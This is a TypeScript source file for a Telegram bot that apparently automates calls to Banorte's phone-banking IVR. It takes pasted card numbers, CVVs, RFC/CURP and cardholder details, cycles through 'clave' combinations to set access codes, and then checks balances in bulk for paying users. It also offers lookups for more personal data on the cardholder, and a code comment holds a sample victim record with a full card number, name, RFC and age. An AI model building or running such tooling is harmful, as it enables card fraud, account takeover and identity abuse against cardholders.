import { Telegraf, Markup, type Context } from "telegraf";
import { and, desc, eq, isNotNull } from "drizzle-orm";
import { db, callLogsTable, authorizedUsersTable } from "@workspace/db";
import { config } from "../lib/config";
import { logger } from "../lib/logger";
import {
  addAuthorizedUser,
  addUserCredits,
  deductUserCredits,
  findUserByUsernameOrId,
  getUserCredits,
  getUserDefaultClave,
  isAuthorized,
  isAdmin as isAdminFromDb,
  listAdminUsers,
  listAuthorizedUsers,
  promoteAdmin,
  refundUserCredits,
  refundSaldoCreditOnce,
  removeAuthorizedUser,
  demoteAdmin,
  setUserDefaultClave,
  updateUserUsername,
} from "../services/access";
import { decryptField, encryptField } from "../lib/crypto";
import {
  getIvrLine,
  setIvrLine,
  getTwilioFromNumbers,
  setTwilioFromNumbers,
  getFixedNip,
  setFixedNip,
  getFixedNewClave,
  setFixedNewClave,
  getIvrAccessCode,
} from "../services/config-store";
import {
  cancelOwnedCall,
  initiateCall,
  NoLineConfiguredError,
} from "../services/calls";
import {
  initialClaveState,
  CLAVE_COMBINATIONS,
  FIXED_CLAVE_CP,
  FIXED_CLAVE_NIP,
  FIXED_CLAVE_PHONE,
  MAX_CLAVE_CALL_ATTEMPTS,
  type ClaveState,
} from "../twilio/clave";
import { transcribeAudio } from "../services/transcription";
import { formatBalanceMessage } from "../services/balance";
import {
  parseMasaldoLine,
  parseSaldoLine,
  birthDateFromRfc,
  ageFromBirthDate,
  type ParsedSaldoLine,
} from "./card-input";
import {
  formatReportCardLine,
  formatReportFailure,
  formatReportSuccess,
  splitReportEntries,
} from "./report-format";
import { notifyMassCallEnd } from "../services/mass-batch";
import {
  lookupIonosCurps,
  lookupIonosPeopleByNames,
  lookupIonosPerson,
} from "../services/ionos-enrichment";
import {
  formatCurpNameResults,
  formatCurpResults,
  formatDatosResult,
  MAX_CURP_BATCH,
  parseCurpNameQueries,
  parseCurpPrefixes,
  parseDatosQuery,
} from "./datos-command";
export { parseMasaldoLine } from "./card-input";

export const bot = new Telegraf(config.telegram.botToken);

type TelegramButtonStyle = "primary" | "success" | "danger";

/**
 * Bot API 9.4 permite colorear botones, aunque Telegraf 4 todavía no incluye
 * `style` en sus tipos. El campo sí se conserva en el JSON enviado a Telegram.
 */
function styledCallback(
  text: string,
  data: string,
  style: TelegramButtonStyle,
): ReturnType<typeof Markup.button.callback> {
  return { ...Markup.button.callback(text, data), style } as ReturnType<
    typeof Markup.button.callback
  >;
}

function styledUrl(
  text: string,
  url: string,
  style: TelegramButtonStyle,
): ReturnType<typeof Markup.button.url> {
  return { ...Markup.button.url(text, url), style } as ReturnType<
    typeof Markup.button.url
  >;
}

// Teléfono, NIP y CP fijos viven en twilio/clave.ts (FIXED_CLAVE_PHONE,
// FIXED_CLAVE_NIP, FIXED_CLAVE_CP): son los mismos en todas las tarjetas.
const PRIMARY_ADMIN_ID = 8366570912;

// ---------------------------------------------------------------------------
// Wizard para /clave: pegar bloque → datos de tarjeta (si no vinieron en bloque)
// ---------------------------------------------------------------------------
// NIP y nueva clave son siempre fijos (configurados con /fijos); no se piden.
// Pasos: paste → cardData (opcional, solo si expiry/CVV no vinieron en el bloque).
type ClaveStep = "paste" | "cardData";

interface ClaveWizard {
  step: ClaveStep;
  card?: string;
  expiry?: string;     // MM/AA — ej: "08/27"
  cvv?: string;
  birthDate?: string;  // extraída del RFC, formato DD/MM/YYYY
  age?: string;
  postalCode?: string;
  rfc?: string;        // RFC/CURP original (para el reporte de admin)
  cardholderName?: string;
  /** Si true, al completar la clave se lanza automáticamente la consulta de saldo. */
  pendingSaldo?: boolean;
}

const CLAVE_STEP_PROMPT: Record<ClaveStep, string> = {
  paste:    "📋 Pegá el bloque de información de la tarjeta:",
  cardData: "💳 Pegá los datos de la tarjeta:\n`5264246815085179|08|2027|231`\n(número|mes|año|CVV — también funciona con /)",
};

/** Estado de wizards activos, indexado por chatId. */
const claveWizards = new Map<string, ClaveWizard>();

// ---------------------------------------------------------------------------
// Wizard para /masaldo (combo masivo clave+saldo)
// ---------------------------------------------------------------------------
interface MasaldoWizard {
  step: "awaiting_cards";
}

const masaldoWizards = new Map<string, MasaldoWizard>();

// ---------------------------------------------------------------------------
// Tracking de lotes /masaldo para resumen consolidado
// ---------------------------------------------------------------------------
interface MasaldoBatch {
  total: number;
  pending: number;
  succeeded: number;
  failed: number;
  endedCallSids: Set<string>;
}
const masaldoBatches = new Map<string, MasaldoBatch>();

export function registerMasaldoBatch(chatId: string, total: number): void {
  masaldoBatches.set(chatId, {
    total, pending: total, succeeded: 0, failed: 0, endedCallSids: new Set(),
  });
}

export function notifyMasaldoComboEnd(
  chatId: string,
  succeeded: boolean,
  callSid?: string,
): void {
  const batch = masaldoBatches.get(chatId);
  if (!batch) return;
  if (callSid) {
    if (batch.endedCallSids.has(callSid)) return;
    batch.endedCallSids.add(callSid);
  }
  batch.pending--;
  if (succeeded) batch.succeeded++;
  else batch.failed++;
  if (batch.pending <= 0) {
    masaldoBatches.delete(chatId);
    const emoji = batch.failed === 0 ? "✅" : batch.succeeded === 0 ? "❌" : "⚠️";
    void sendMessageQueued(
      chatId,
      `${emoji} *Resumen /masaldo:* ${batch.succeeded}/${batch.total} completados` +
      (batch.failed > 0 ? `, ${batch.failed} fallaron` : ""),
      { parse_mode: "Markdown" },
    );
  }
}

// ---------------------------------------------------------------------------
// Batch tracking para /mass (consulta masiva de saldo)
// Lógica pura en services/mass-batch.ts; aquí solo se registra el callback
// que envía el aviso al usuario cuando ≥50% de las llamadas fueron rechazadas.
// ---------------------------------------------------------------------------
export { notifyMassCallEnd };
import { registerMassBatch as _registerMassBatch } from "../services/mass-batch";

/**
 * Abre un nuevo batch /mass para `chatId` con los CallSids exactos lanzados.
 * Al completarse, si ≥50% de las llamadas fallaron por clave rechazada
 * se envía automáticamente un aviso al usuario.
 */
export function registerMassBatch(chatId: string, callSids: string[]): void {
  const total = callSids.length;
  if (total === 0) return;
  let progressMessageId: number | undefined;
  let desiredProgress = `📦 Consultando 1 de ${total}...`;
  const updateProgress = (text: string): void => {
    desiredProgress = text;
    if (progressMessageId !== undefined) {
      void bot.telegram.editMessageText(chatId, progressMessageId, undefined, text).catch(() => {});
    }
  };
  void bot.telegram.sendMessage(chatId, desiredProgress)
    .then((message) => {
      progressMessageId = message.message_id;
      if (desiredProgress !== `📦 Consultando 1 de ${total}...`) {
        void bot.telegram.editMessageText(chatId, progressMessageId, undefined, desiredProgress).catch(() => {});
      }
    })
    .catch((err) => logger.warn({ err, chatId }, "mass progress message failed"));
  _registerMassBatch(chatId, callSids, (codeRejected, batchTotal) => {
    if (progressMessageId !== undefined) {
      void bot.telegram.editMessageText(
        chatId,
        progressMessageId,
        undefined,
        `✅ Consultas completadas: ${batchTotal}/${batchTotal}`,
      ).catch(() => {});
    }
    desiredProgress = `✅ Consultas completadas: ${batchTotal}/${batchTotal}`;
    if (codeRejected > 0 && codeRejected >= Math.ceil(batchTotal / 2)) {
      void sendMessageQueued(
        chatId,
        "⚠️ *Clave posiblemente rechazada*\n\n" +
        `${codeRejected} de ${batchTotal} llamadas fallaron porque el IVR rechazó la clave de acceso.\n\n` +
        "Tu clave guardada puede haber caducado o fue cambiada externamente. " +
        "Actualizala con `/miclave XXXXXX` antes de volver a consultar.",
        { parse_mode: "Markdown" },
      );
    }
  }, (completed, batchTotal) => {
    if (progressMessageId === undefined || completed >= batchTotal) return;
    updateProgress(`📦 Consultando ${Math.min(completed + 1, batchTotal)} de ${batchTotal}...`);
  });
}

// ---------------------------------------------------------------------------
// Tarjetas bloqueadas — marcadas automáticamente cuando el banco transfiere
// al ejecutivo de inmediato (sin que se haya ingresado ningún dato personal).
// Se excluyen de futuras consultas de /masaldo y /mass para no gastar llamadas.
// ---------------------------------------------------------------------------
const blockedCards = new Set<string>();

/**
 * Marca una tarjeta como bloqueada en el Set en memoria.
 * `cardLast4` son los últimos 4 dígitos de la tarjeta.
 * La notificación al usuario la envía el llamador (handleStatus) mediante failClave.
 */
export function markCardBlocked(cardLast4: string): void {
  if (!cardLast4) return;
  blockedCards.add(cardLast4);
}

/** Devuelve true si la tarjeta (últimos 4 dígitos) ya fue marcada como bloqueada. */
export function isCardBlocked(cardLast4: string): boolean {
  return blockedCards.has(cardLast4);
}

/** Desbloquea una tarjeta (o todas si no se pasa last4). */
export function unblockCard(cardLast4?: string): void {
  if (cardLast4) {
    blockedCards.delete(cardLast4);
  } else {
    blockedCards.clear();
  }
}

/**
 * Consulta el historial para saber si una tarjeta (últimos 4 dígitos) ya
 * tiene una clave generada exitosamente. Devuelve además el último saldo
 * registrado para esa tarjeta, si existe.
 */
async function getCardClaveHistory(
  cardLast4: string,
): Promise<{
  hasClave: boolean;
  lastBalance?: string;
  lastConsultation?: { username?: string; userId: string; createdAt: Date };
  metadata?: { rfc?: string; age?: string; name?: string; createdAt?: Date };
}> {
  const [claveLogs, saldoLogs] = await Promise.all([
    db
      .select({ questionState: callLogsTable.questionState, createdAt: callLogsTable.createdAt })
      .from(callLogsTable)
      .where(
        and(
          eq(callLogsTable.cardLast4, cardLast4),
          eq(callLogsTable.callType, "clave"),
        ),
      )
      .orderBy(desc(callLogsTable.id))
      .limit(10),
    db
      .select({
        questionState: callLogsTable.questionState,
        createdAt: callLogsTable.createdAt,
        telegramUserId: callLogsTable.telegramUserId,
        telegramUsername: authorizedUsersTable.telegramUsername,
      })
      .from(callLogsTable)
      .leftJoin(
        authorizedUsersTable,
        eq(authorizedUsersTable.telegramUserId, callLogsTable.telegramUserId),
      )
      .where(
        and(
          eq(callLogsTable.cardLast4, cardLast4),
          eq(callLogsTable.callType, "saldo"),
        ),
      )
      .orderBy(desc(callLogsTable.id))
      .limit(5),
  ]);

  const hasClave = claveLogs.some(
    (r) => (r.questionState as Record<string, unknown> | null)?.["succeeded"] === true,
  );
  const lastBalance = saldoLogs
    .map((r) => (r.questionState as Record<string, unknown> | null)?.["balanceText"] as string | undefined)
    .find((b) => !!b);
  const lastBalanceLog = saldoLogs.find(
    (r) => !!(r.questionState as Record<string, unknown> | null)?.["balanceText"],
  );
  const lastConsultation = lastBalanceLog
    ? {
        username: lastBalanceLog.telegramUsername ?? undefined,
        userId: lastBalanceLog.telegramUserId,
        createdAt: lastBalanceLog.createdAt,
      }
    : undefined;
  const source = claveLogs[0] ?? saldoLogs[0];
  const sourceState = source?.questionState as Record<string, unknown> | null | undefined;
  const metadata = sourceState && (sourceState["rfcForAdmin"] || sourceState["cardholderNameForAdmin"])
    ? {
        rfc: typeof sourceState["rfcForAdmin"] === "string" ? decryptField(sourceState["rfcForAdmin"]) ?? undefined : undefined,
        age: typeof sourceState["ageForAdmin"] === "string" ? decryptField(sourceState["ageForAdmin"]) ?? undefined : undefined,
        name: typeof sourceState["cardholderNameForAdmin"] === "string" ? decryptField(sourceState["cardholderNameForAdmin"]) ?? undefined : undefined,
        createdAt: source.createdAt,
      }
    : undefined;

  return { hasClave, lastBalance, lastConsultation, metadata };
}

function formatConsultationDate(date: Date): string {
  const parts = new Intl.DateTimeFormat("en-US", {
    timeZone: "America/Mexico_City",
    hour: "2-digit",
    minute: "2-digit",
    hour12: true,
    month: "2-digit",
    day: "2-digit",
    year: "2-digit",
  }).formatToParts(date);
  const value = (type: Intl.DateTimeFormatPartTypes): string =>
    parts.find((part) => part.type === type)?.value ?? "";
  return `${value("hour")}:${value("minute")}${value("dayPeriod").toLowerCase()} ` +
    `${value("month")}/${value("day")}/${value("year")}`;
}

/** Mensaje de aviso cuando una tarjeta ya tiene clave generada. */
function alreadyClavedMsg(cardLast4: string, lastBalance?: string, metadata?: { rfc?: string; age?: string; name?: string; createdAt?: Date }): string {
  let msg =
    `ℹ️ La tarjeta \`****${cardLast4}\` ya tiene una clave generada con éxito en el historial.\n` +
    `No se inició una llamada nueva.`;
  if (lastBalance) {
    msg += `\n\n*Último saldo registrado:*\n${formatBalanceMessage(lastBalance, `****${cardLast4}`, metadata)}`;
  }
  return msg;
}

// ---------------------------------------------------------------------------
// Wizard para /mass (consulta masiva de saldo)
// ---------------------------------------------------------------------------
interface MassSaldoWizard {
  step: "awaiting_cards";
}

const massSaldoWizards = new Map<string, MassSaldoWizard>();

// ---------------------------------------------------------------------------
// Wizard para /ss cuando el usuario no manda la tarjeta inline
// ---------------------------------------------------------------------------
const ssSaldoWizards = new Map<string, { step: "awaiting_card" }>();
const datosWizards = new Set<string>();
const curpWizards = new Set<string>();

// ---------------------------------------------------------------------------
// Barra de progreso — se actualiza cada 5 s mientras la llamada está en curso
// y se elimina automáticamente cuando termina.
// ---------------------------------------------------------------------------
const PROGRESS_BAR_WIDTH  = 15;
const SALDO_MAX_SEC       = 60;
const CLAVE_MAX_SEC       = 240;
export const TOTAL_CLAVE_COMBOS = MAX_CLAVE_CALL_ATTEMPTS - 1;

interface ProgressHandle {
  chatId:    string;
  messageId: number;
  startTime: number;
  callType:  "saldo" | "clave";
  cardLast4: string;
  attempt:   number;
  intervalId: ReturnType<typeof setInterval>;
  /** true cuando es el flujo combinado clave+saldo (/saldo). */
  isCombo:   boolean;
}

const progressHandles = new Map<string, ProgressHandle>();

function renderBar(elapsed: number, maxSec: number): string {
  const ratio  = Math.min(elapsed / maxSec, 0.99);
  const filled = Math.floor(ratio * PROGRESS_BAR_WIDTH);
  const empty  = PROGRESS_BAR_WIDTH - filled - 1;
  return "▓".repeat(filled) + "▒" + "░".repeat(Math.max(empty, 0));
}

function fmtTime(sec: number): string {
  return `${Math.floor(sec / 60)}:${String(sec % 60).padStart(2, "0")}`;
}

function buildProgressText(h: ProgressHandle): string {
  const elapsed = Math.floor((Date.now() - h.startTime) / 1000);
  const maxSec  = h.callType === "saldo" ? SALDO_MAX_SEC : CLAVE_MAX_SEC;
  const bar     = renderBar(elapsed, maxSec);
  const pct     = Math.min(Math.floor((elapsed / maxSec) * 100), 99);
  if (h.callType === "saldo") {
    const prefix = h.isCombo ? "Fase 2/2: " : "";
    return `💰 ${prefix}Consultando saldo ****${h.cardLast4}\n${bar}  ${pct}%  ⏱ ${fmtTime(elapsed)}`;
  }
  const prefix = h.isCombo ? "Fase 1/2: " : "";
  const attemptLine = isAdmin(Number(h.chatId))
    ? `Intento ${h.attempt + 1} de ${TOTAL_CLAVE_COMBOS}\n`
    : "";
  return (
    `🔐 ${prefix}Generando clave ****${h.cardLast4}\n` +
    attemptLine +
    `${bar}  ${pct}%  ⏱ ${fmtTime(elapsed)}`
  );
}

function progressKeyboard(callSid: string) {
  return Markup.inlineKeyboard([
    styledCallback("🛑 Cancelar llamada", `cancel_call:${callSid}`, "danger"),
  ]);
}

/**
 * Envía un mensaje a Telegram respetando los rate-limits de la API.
 * Si Telegram devuelve 429, programa un reintento automático después del
 * `retry_after` indicado. Máximo 2 reintentos; fire-and-forget tras el primer
 * intento fallido para no bloquear el hilo principal.
 */
export async function sendMessageQueued(
  chatId: string,
  text: string,
  options?: Parameters<typeof bot.telegram.sendMessage>[2],
  requireDelivery = false,
): Promise<boolean> {
  const attempt = async (retriesLeft: number): Promise<boolean> => {
    try {
      await bot.telegram.sendMessage(chatId, text, options);
      return true;
    } catch (err: any) {
      const retryAfter: number | undefined = err?.response?.parameters?.retry_after;
      if (retryAfter !== undefined && retriesLeft > 0) {
        logger.warn({ chatId, retryAfter, retriesLeft }, "telegram 429 — reintentando tras el delay");
        if (requireDelivery) {
          await new Promise((resolve) => setTimeout(resolve, (retryAfter + 1) * 1000));
          return attempt(retriesLeft - 1);
        }
        setTimeout(() => void attempt(retriesLeft - 1), (retryAfter + 1) * 1000);
        return false;
      } else {
        logger.error({ err, chatId }, "telegram sendMessage falló sin más reintentos");
        return false;
      }
    }
  };
  return attempt(2);
}

export async function sendDataLookupPrompt(chatId: string, callLogId: number): Promise<void> {
  await sendMessageQueued(
    chatId,
    "🔎 ¿Deseas buscar más datos de esta persona?",
    Markup.inlineKeyboard([
      [
        styledCallback("✅ Sí, buscar más datos", `more_data:${callLogId}`, "success"),
        styledCallback("No", `no_more_data:${callLogId}`, "danger"),
      ],
    ]),
  );
}

/**
 * Envía un archivo a Telegram respetando el rate-limit de la API.
 * Los reportes se generan en memoria antes del envío; si Telegram responde
 * 429, conserva el archivo y lo reintenta después del `retry_after` indicado.
 * Esto evita que un reporte ya generado se pierda durante un lote masivo.
 */
export async function sendDocumentQueued(
  chatId: string,
  document: Parameters<typeof bot.telegram.sendDocument>[1],
  options?: Parameters<typeof bot.telegram.sendDocument>[2],
): Promise<void> {
  const attempt = async (retriesLeft: number): Promise<void> => {
    try {
      await bot.telegram.sendDocument(chatId, document, options);
    } catch (err: any) {
      const retryAfter: number | undefined = err?.response?.parameters?.retry_after;
      if (retryAfter !== undefined && retriesLeft > 0) {
        logger.warn(
          { chatId, retryAfter, retriesLeft },
          "telegram 429 al enviar documento — reintentando tras el delay",
        );
        setTimeout(() => void attempt(retriesLeft - 1), (retryAfter + 1) * 1000);
      } else {
        // No incluir el objeto completo: cuando el documento es un Buffer,
        // Telegram/Telegraf lo serializa como miles de números en los logs.
        logger.error(
          { chatId, error: String(err) },
          "telegram sendDocument falló sin más reintentos",
        );
      }
    }
  };
  await attempt(2);
}

export async function startCallProgress(
  callSid:   string,
  chatId:    string,
  callType:  "saldo" | "clave",
  cardLast4: string,
  attempt    = 0,
  isCombo    = false,
): Promise<void> {
  // Los reintentos de combo (attempt > 0) no generan un mensaje nuevo
  // SIEMPRE QUE retainCallProgress ya haya migrado el handle al nuevo SID.
  // Si el servidor se reinició, el handle se perdió y hay que crear uno nuevo
  // para que el usuario siga viendo progreso, aunque sea a partir del intento N.
  if (attempt > 0 && progressHandles.has(callSid)) return;

  const startTime = Date.now();
  const draft = { chatId, startTime, callType, cardLast4, attempt, isCombo, messageId: 0, intervalId: undefined as any };
  let messageId: number;
  try {
    const msg = await bot.telegram.sendMessage(
      chatId,
      buildProgressText(draft),
      progressKeyboard(callSid),
    );
    messageId = msg.message_id;
  } catch (err) {
    logger.error({ err, chatId }, "failed to send call progress message");
    return;
  }
  const handle: ProgressHandle = {
    ...draft,
    messageId,
    intervalId: setInterval(async () => {
      const h = progressHandles.get(callSid);
      if (!h) return;
      try {
        await bot.telegram.editMessageText(
          h.chatId,
          h.messageId,
          undefined,
          buildProgressText(h),
          progressKeyboard(callSid),
        );
      } catch { /* rate-limit o "not modified" — ignorar */ }
    }, 30_000),
  };
  progressHandles.set(callSid, handle);
}

/**
 * Muta la barra de progreso existente (creada para la fase de clave) a la fase
 * de saldo, reutilizando el mismo mensaje de Telegram sin borrarlo ni crear uno
 * nuevo.  Se usa en el flujo combinado (/saldo) cuando la clave se programó con
 * éxito y arranca automáticamente la consulta de saldo.
 *
 * Si no existe handle para `oldSid` (p.ej. la llamada de clave fue un reintento
 * y la barra ya se eliminó antes), no hace nada: handleStatus lanzará la
 * llamada de saldo igualmente, pero sin barra de progreso.
 */
export function transitionCallProgress(oldSid: string, newSid: string): boolean {
  const h = progressHandles.get(oldSid);
  if (!h) return false;
  clearInterval(h.intervalId);
  progressHandles.delete(oldSid);

  const updated: ProgressHandle = {
    ...h,
    callType:  "saldo",
    startTime: Date.now(),
    intervalId: setInterval(async () => {
      const current = progressHandles.get(newSid);
      if (!current) return;
      try {
        await bot.telegram.editMessageText(
          current.chatId,
          current.messageId,
          undefined,
          buildProgressText(current),
          progressKeyboard(newSid),
        );
      } catch { /* rate-limit o "not modified" — ignorar */ }
    }, 30_000),
  };
  progressHandles.set(newSid, updated);

  // Editar el mensaje de Telegram de inmediato para mostrar la fase 2.
  void bot.telegram.editMessageText(
    updated.chatId,
    updated.messageId,
    undefined,
    buildProgressText(updated),
    progressKeyboard(newSid),
  ).catch(() => { /* ignorar si el mensaje ya no existe */ });
  return true;
}

export function stopCallProgress(callSid: string): void {
  const h = progressHandles.get(callSid);
  if (!h) return;
  clearInterval(h.intervalId);
  progressHandles.delete(callSid);
  bot.telegram.deleteMessage(h.chatId, h.messageId).catch(() => {});
}

/**
 * Migra la barra de progreso de una llamada de clave que falló al SID de la
 * nueva llamada de reintento, SIN borrar el mensaje de Telegram.
 * Se usa en el flujo combinado (/saldo) para que el usuario siga viendo
 * "Fase 1/2" mientras el bot reintenta con otra combinación.
 *
 * Si no existe handle para `oldSid` (la barra ya fue eliminada o nunca se
 * creó), la función es no-op: el reintento arranca sin barra de progreso.
 */
export function retainCallProgress(oldSid: string, newSid: string, newAttempt: number): void {
  const h = progressHandles.get(oldSid);
  if (!h) return;
  clearInterval(h.intervalId);
  progressHandles.delete(oldSid);

  const updated: ProgressHandle = {
    ...h,
    attempt:   newAttempt,
    startTime: Date.now(),
    intervalId: setInterval(async () => {
      const current = progressHandles.get(newSid);
      if (!current) return;
      try {
        await bot.telegram.editMessageText(
          current.chatId,
          current.messageId,
          undefined,
          buildProgressText(current),
          progressKeyboard(newSid),
        );
      } catch { /* rate-limit o "not modified" — ignorar */ }
    }, 30_000),
  };
  progressHandles.set(newSid, updated);

  // Editar el mensaje inmediatamente para reflejar el nuevo número de intento.
  void bot.telegram.editMessageText(
    updated.chatId,
    updated.messageId,
    undefined,
    buildProgressText(updated),
    progressKeyboard(newSid),
  ).catch(() => { /* ignorar si el mensaje ya no existe */ });
}

/**
 * Devuelve los números de salida configurados.
 * Si no hay ninguno guardado, cae al número predeterminado de la cuenta.
 */
async function getFromNumbers(): Promise<string[]> {
  const stored = await getTwilioFromNumbers();
  return stored.length > 0 ? stored : [config.twilio.phoneNumber];
}

/**
 * Extrae card (16 dígitos), edad, código postal y fecha de nacimiento (del RFC)
 * del bloque de texto con formato:
 *
 *   🔎 Información encontrada
 *   💳 card : 5264246816017494
 *   👤 Nombre : LEONOR REYNA GUEVARA
 *   🪪 curp/rfc : REGL551229U13
 *   🎂 años : 70 años
 *   📮 postal : Cp 78635
 */
function parseClaveBlock(text: string): {
  card?: string;
  age?: string;
  postalCode?: string;
  birthDate?: string;
  rfc?: string;
} {
  // Tarjeta: 16 dígitos en la línea de "card"
  const cardMatch = text.match(/card\s*[:\-]?\s*(\d{16})/i)
    ?? text.match(/💳[^\d]*(\d{16})/);
  // RFC/CURP: 4 letras + 6+ alfanuméricos en la línea de "curp/rfc"
  const rfcMatch  = text.match(/(?:curp|rfc)\s*[:\-]\s*([A-ZÁÉÍÓÚÑ&]{4}\d{6}[A-Z0-9]*)/i)
    ?? text.match(/🪪[^\w]*([A-ZÁÉÍÓÚÑ&]{4}\d{6}[A-Z0-9]*)/i);
  // Edad: número seguido de "años" en la línea de "años"
  const ageMatch  = text.match(/años?\s*[:\-][^\d]*(\d{1,3})\s*años?/i)
    ?? text.match(/🎂[^\d]*(\d{1,3})\s*años?/i);
  // CP: 5 dígitos en la línea de "postal" (puede venir precedido de "Cp")
  const cpMatch   = text.match(/postal\s*[:\-][^\d]*(?:Cp\s*)?(\d{5})\b/i)
    ?? text.match(/📮[^\d]*(?:Cp\s*)?(\d{5})\b/i);

  const birthDate = rfcMatch?.[1] ? birthDateFromRfc(rfcMatch[1]) : undefined;

  // Edad: explícita en el texto o calculada automáticamente desde el RFC
  const ageRaw = ageMatch?.[1];
  const age = ageRaw
    ? String(Number(ageRaw)).padStart(2, "0")
    : birthDate
    ? ageFromBirthDate(birthDate)
    : undefined;

  // CP: del texto o el fijo de la operación
  const postalCode = cpMatch?.[1] ?? FIXED_CLAVE_CP;

  return {
    card:      cardMatch?.[1],
    age,
    postalCode,
    birthDate,
    rfc:       rfcMatch?.[1],
  };
}

/**
 * Detecta una línea con datos de tarjeta en formato:
 *   5264246815085179|08|2027|231  (número|mes|año|CVV)
 *   5264246815085179/08/2027/231  (también con /)
 * Retorna { card, expiry: "MM/AA", cvv } o undefined si no coincide.
 */
function parseCardLine(text: string): { card: string; expiry: string; cvv: string } | undefined {
  const m = text.match(/(\d{16})[|/](\d{2})[|/](\d{2,4})[|/](\d{3})/);
  if (!m) return undefined;
  const [, card, month, year, cvv] = m;
  const yy = year!.length === 4 ? year!.slice(2) : year!;
  return { card, expiry: `${month}/${yy}`, cvv };
}

function validateClaveStep(step: ClaveStep, value: string): string | null {
  switch (step) {
    case "paste":
      return null; // validación especial en el handler
    case "cardData":
      return parseCardLine(value)
        ? null
        : "❌ Formato incorrecto. Mandá los datos así:\n`5264246815085179|08|2027|231`\n(número|mes|año|CVV — también funciona con /)";
  }
}

function describeTwilioError(err: unknown): string | null {
  if (err && typeof err === "object") {
    const e = err as { message?: unknown; code?: unknown };
    const parts: string[] = [];
    if (typeof e.message === "string" && e.message.trim()) parts.push(e.message.trim());
    if (typeof e.code === "number" || typeof e.code === "string") parts.push(`(código ${e.code})`);
    if (parts.length) return parts.join(" ");
  }
  return null;
}

const HELP = [
  "🤖✨ *SaldosB — Comandos disponibles*",
  "",
  "━━━━━━━━━━━━━━━━━━━━",
  "💳 /saldo — *Primera vez con tu tarjeta*",
  "Si aún no tiene clave, la genero automáticamente y luego consulto el saldo en una sola sesión ✨",
  "📋 Formato: `tarjeta/mm/aa/CVV RFC [CP]`",
  "Ej: `5264246815085179/08/27/231 REGL551229U13 78635`",
  "",
  "━━━━━━━━━━━━━━━━━━━━",
  "💰 /ss — *Tu tarjeta ya tiene clave*",
  "Consulto el saldo directo sin generar clave 🚀",
  "📋 Solo el número de tarjeta (16 dígitos)",
  "",
  "━━━━━━━━━━━━━━━━━━━━",
  "📦 /masaldo — *Primera vez, varias tarjetas*",
  "Igual que /saldo pero para varias a la vez ⚡",
  "📋 Una línea por tarjeta: `tarjeta/mm/aa/CVV RFC [CP]`",
  "",
  "━━━━━━━━━━━━━━━━━━━━",
  "🔥 /mass — *Varias tarjetas con clave ya asignada*",
  "Igual que /ss pero para varias a la vez",
  "📋 Una tarjeta por línea (16 dígitos)",
  "",
  "━━━━━━━━━━━━━━━━━━━━",
  "🪙 /miscreditos — Ve cuántos créditos tienes disponibles",
  "",
  "📋 /historial — Resumen de tus consultas recientes",
  "   Solo muestra la terminación de tarjeta y el saldo obtenido",
  "",
  "🔎 /datos — Buscar datos por nombre completo y RFC (10 caracteres)",
  "📋 Formato: `/datos NOMBRE COMPLETO ABCD010101`",
  "",
  "🪪 /curp — Buscar CURP por nombre completo o consultar varios RFC",
  "📋 Formato: `/curp NOMBRE COMPLETO` o `/curp ABCD010101`",
  "",
  "💳 /cargar — Cargar créditos → contacta @SALDOSB",
].join("\n");

function menuKeyboard(userId: number | undefined) {
  const rows = [
    [
      styledCallback("🔐💰 Clave + Saldo", "saldo_btn", "success"),
      styledCallback("📦✨ Masivo Clave + Saldo", "masaldo_btn", "primary"),
    ],
    [
      styledCallback("💳💵 Saldo", "ss_btn", "success"),
      styledCallback("🔥📊 Masivo Saldo", "mass_btn", "primary"),
    ],
    [
      styledCallback("🔎🌈 Consultar datos", "datos_btn", "primary"),
      styledCallback("🪪✨ Consultar CURPs", "curp_btn", "primary"),
    ],
    [styledCallback("🪙💎 Créditos", "creditos_btn", "success")],
    [
      styledUrl(
        "🌐🚀 Modo web",
        "https://telegram-auto-dial-1.replit.app",
        "primary",
      ),
    ],
  ];
  if (isAdmin(userId)) {
    rows.push([styledCallback("🛡️ Admin", "admin_menu_btn", "danger")]);
  }
  return Markup.inlineKeyboard(rows);
}

function getText(ctx: Context): string {
  const msg = ctx.message as { text?: string } | undefined;
  return msg?.text ?? "";
}

function getArgs(ctx: Context): string[] {
  return getText(ctx).trim().split(/\s+/).slice(1);
}

async function ensureAuthorized(ctx: Context): Promise<boolean> {
  const userId = ctx.from?.id;
  if (!userId) return false;
  const authorized = await isAuthorized(String(userId));
  if (!authorized) {
    await ctx.reply(
      WELCOME_MESSAGE + `\n\n🚫 *No estás autorizado.*\n\nPara acceder pedile a un admin que te agregue con tu ID: \`${userId}\``,
      { parse_mode: "Markdown" },
    );
  } else if (ctx.from?.username) {
    // Mantener @username actualizado en segundo plano.
    void updateUserUsername(String(userId), ctx.from.username);
  }
  return authorized;
}

async function ensurePrivateConsultation(ctx: Context): Promise<boolean> {
  if (ctx.chat?.type === "private") return true;
  await ctx.reply(
    "🔒 Por privacidad, las consultas y los datos de tarjeta solo se aceptan en el chat privado del bot.",
  );
  return false;
}

function isAdmin(userId: number | undefined): boolean {
  return isAdminFromDb(userId);
}

function isPrimaryAdmin(userId: number | undefined): boolean {
  return userId !== undefined &&
    config.telegram.adminUserIdsSeed.includes(String(userId));
}

async function ensureAdmin(ctx: Context): Promise<boolean> {
  if (!isAdmin(ctx.from?.id)) {
    await ctx.reply("🚫 Este comando es solo para el administrador.", { parse_mode: "Markdown" });
    return false;
  }
  return true;
}

const WELCOME_MESSAGE =
  "🔐 *BIENVENIDO A SALDIBOT* 🤖\n\n" +
  "Servicio privado y exclusivo para consultas masivas de saldos Banorte débito.\n" +
  "⏱️ Tiempo aproximado: *5 minutos por pieza*.\n\n" +
  "🛡️ *Privacidad estricta:* la información es confidencial y su acceso está limitado exclusivamente a personal autorizado.\n\n" +
  "⚡ *Rápido · Seguro · Restringido*\n\n" +
  "🚫 Uso reservado.\n" +
  "🪙 Contacta con el administrador para recargar tus créditos.";

export const ADMIN_COMMANDS = [
  { command: "saldo",       description: "Clave + saldo automático para una tarjeta" },
  { command: "ss",          description: "Consulta el saldo de una tarjeta" },
  { command: "mass",        description: "Consulta saldo de varias tarjetas en paralelo" },
  { command: "masaldo",     description: "Clave + saldo automático en varias tarjetas" },
  { command: "datos",       description: "Buscar datos por nombre completo y RFC" },
  { command: "curp",        description: "Buscar CURP por nombre o RFC" },
  { command: "menu",        description: "Abrir el menú principal" },
  { command: "cancelar",    description: "Cancelar la operación actual" },
  { command: "history",     description: "Últimas llamadas" },
  { command: "miscreditos", description: "Ver tus créditos disponibles" },
  { command: "miclave",     description: "Ver o guardar tu clave personal de acceso" },
  { command: "registros",   description: "Registro completo de claves generadas con saldo" },
